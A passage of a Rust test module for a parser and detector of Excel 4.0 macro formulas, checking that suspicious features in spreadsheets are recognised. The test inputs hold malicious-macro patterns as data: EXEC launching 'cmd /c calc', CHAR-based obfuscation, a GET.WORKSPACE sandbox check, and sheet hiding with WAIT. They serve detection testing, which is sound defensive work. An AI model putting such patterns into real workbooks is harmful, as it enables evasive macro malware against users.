    fn formulas_as_text_are_taken_apart() {
        for (formula, shown) in [
            (
                "=EXEC(\"cmd \"\"/c\"\" calc\")",
                "EXEC(\"cmd \"\"/c\"\" calc\")",
            ),
            (
                "CHAR(104)&CHAR( 116 ) & \"tp\"",
                "CHAR(104)&CHAR(116)&\"tp\"",
            ),
            (
                "IF(GET.WORKSPACE(13)<770, CLOSE(FALSE),)",
                "IF(GET.WORKSPACE(13)<770,CLOSE(FALSE),)",
            ),
            ("-(1+2)*3^2%", "-(1+2)*(3^2%)"),
            (
                "$B$5+Sheet2!A1+'My sheet'!C3:D4+R2C3+1.5E2",
                "(((B5+Sheet2!A1)+My sheet!C3)+C2)+150",
            ),
            ("FORMULA(\"=HALT()\",R[1]C[-1])", "FORMULA(\"=HALT()\",A3)"),
            ("total=name.x+{1,2}+#N/A", "total=((name.x+?)+?)"),
            ("RUN(A1,)", "RUN(A1,)"),
        ] {
            let parsed = parse(formula, Some((1, 1))).unwrap_or_else(|| panic!("{formula}"));
            assert_eq!(show(&parsed), shown);
        }
        // What is no formula, and brackets without end
        for broken in [
            "",
            "EXEC(",
            "1+",
            "\"open",
            "A1 B1",
            "a)",
            "'Sheet!A1",
            &"(".repeat(5000),
            &"-".repeat(5000),
        ] {
            assert_eq!(parse(broken, None), None, "{broken}");
        }
        // A cell that is named by steps needs the cell that the formula is in
        assert_eq!(parse("R[1]C", None), Some(Expr::Name("R[1]C".into())));
        assert_eq!(cell_at("AA10", None), Some((9, 26)));
        assert_eq!(cell_at("R[-2]C", Some((1, 0))), None);
        assert_eq!(cell_at("RC", Some((4, 2))), Some((4, 2)));
        // Many texts that are joined are one list, however many they are
        let long = vec!["CHAR(65)"; 3000].join("&");
        assert!(matches!(parse(&long, None), Some(Expr::Join(pieces)) if pieces.len() == 3000));
    }

    #[test]
    fn formulas_as_tokens_are_taken_apart() {
        // EXEC(CHAR(99)&B1&Sheet!A2, , TRUE), in the older files and in the binary workbooks
        let mut older = vec![0x1e, 99, 0, 0x41, 111, 0, 0x44, 0, 0, 1, 0xc0, 0x08];
        older.extend([0x3a, 2, 0, 1, 0, 0, 0, 0x08, 0x16, 0x1d, 1, 0x42, 3, 110, 0]);
        let mut binary = vec![0x1e, 99, 0, 0x41, 111, 0, 0x44, 0, 0, 0, 0, 1, 0xc0, 0x08];
        binary.extend([
            0x3a, 2, 0, 1, 0, 0, 0, 0, 0, 0x08, 0x16, 0x1d, 1, 0x42, 3, 110, 0,
        ]);
        for (tokens, wide_rows) in [(older, false), (binary, true)] {
            let mut features = DocumentFeatures::default();
            let formula =
                token_formula(&mut features, "A1", &tokens, wide_rows).expect("a formula");
            assert_eq!(show(&formula), "EXEC(CHAR(99)&B1&A2,,TRUE)");
            let Expr::Call(_, arguments) = &formula else {
                panic!("a call");
            };
            let Expr::Join(pieces) = &arguments[0] else {
                panic!("joined texts");
            };
            assert_eq!(
                pieces[2],
                Expr::Cell {
                    sheet: Sheet::Linked(2),
                    row: 1,
                    column: 0
                }
            );
            assert_eq!(
                features.indicators[0].evidence,
                ["A1: EXEC(CHAR(99)&B1&A2,,TRUE)"]
            );
        }
        // A function of an add-in, a sum in its short form, a name, and commands
        let mut features = DocumentFeatures::default();
        let tokens = [
            0x23, 2, 0, 0, 0, 0x1e, 5, 0, 0x19, 0x10, 0, 0, 0x42, 2, 255, 0,
        ];
        let formula = token_formula(&mut features, "A1", &tokens, false).expect("a formula");
        assert_eq!(show(&formula), "NAME2(SUM(5))");
        let hide = [
            0x1d, 1, 0x42, 1, 0x7f, 0x81, 0x1e, 9, 0, 0x42, 1, 0x95, 0x80, 0x03,
        ];
        token_formula(&mut features, "A2", &hide, false).expect("a formula");
        assert_eq!(ids(&features), ["xlm_hides_sheet", "xlm_waits"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["A2: WORKBOOK.HIDE(TRUE)+WAIT(9)"]
        );
        // Brackets that go too deep are not followed
        let mut deep = vec![0x1e, 1, 0];
        deep.extend([0x13; 5000]);
        assert_eq!(token_formula(&mut features, "A3", &deep, false), None);
    }

    #[test]
    fn formulas_as_tokens_are_read() {
        // EXEC("cmd /c calc")
        let mut tokens = vec![0x17, 11, 0];
        tokens.extend(b"cmd /c calc");
        tokens.extend([0x42, 1, 110, 0]);
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "Macro1 R1C1", &tokens, false);
        assert_eq!(ids(&features), ["xlm_runs_program"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["Macro1 R1C1: EXEC(\"cmd /c calc\")"]
        );
        assert!(features.text.contains("cmd /c calc"));

        // CHAR(61)&CHAR(69)&CHAR(88), with text of two bytes a character and a reference
        let mut tokens = Vec::new();
        for number in [61u8, 69, 88] {
            tokens.extend([0x1e, number, 0, 0x41, 111, 0]);
        }
        tokens.extend([0x08, 0x08, 0x17, 2, 1, b'h', 0, b'i', 0, 0x44, 1, 0, 2, 0]);
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "Macro1 R2C1", &tokens, false);
        assert_eq!(ids(&features), ["xlm_obfuscation"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["Macro1 R2C1: CHAR with \"hi\""]
        );

        // FORMULA("=HALT()", A1) is a command, and FWRITELN a function
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "R3C1", &[0x42, 2, 0x60, 0x80], false);
        token_formula(&mut features, "R4C1", &[0x42, 2, 137, 0], false);
        assert_eq!(ids(&features), ["xlm_obfuscation", "xlm_writes_file"]);
        assert_eq!(features.indicators[0].evidence, ["R3C1: FORMULA"]);
        assert_eq!(features.indicators[1].evidence, ["R4C1: FWRITELN"]);

        // A harmless formula, and tokens that are cut off or not known
        let mut features = DocumentFeatures::default();
        token_formula(
            &mut features,
            "R1C1",
            &[0x1e, 1, 0, 0x1e, 2, 0, 0x03],
            false,
        );
        token_formula(
            &mut features,
            "R1C1",
            &[0x41, 4, 0, 0x42, 2, 0xff, 0],
            false,
        );
        token_formula(&mut features, "R1C1", &[0x17, 200, 0, b'a'], false);
        token_formula(&mut features, "R1C1", &[0x17], false);
        token_formula(&mut features, "R1C1", &[0x42, 1, 110], false);
        token_formula(&mut features, "R1C1", &[0xff, 0x42, 1, 110, 0], false);
        token_formula(
            &mut features,
            "R1C1",
            &[0x19, 0x04, 0xff, 0xff, 0x42, 1, 110, 0],
            false,
        );
        assert_eq!(ids(&features), Vec::<&str>::new());
    }
}
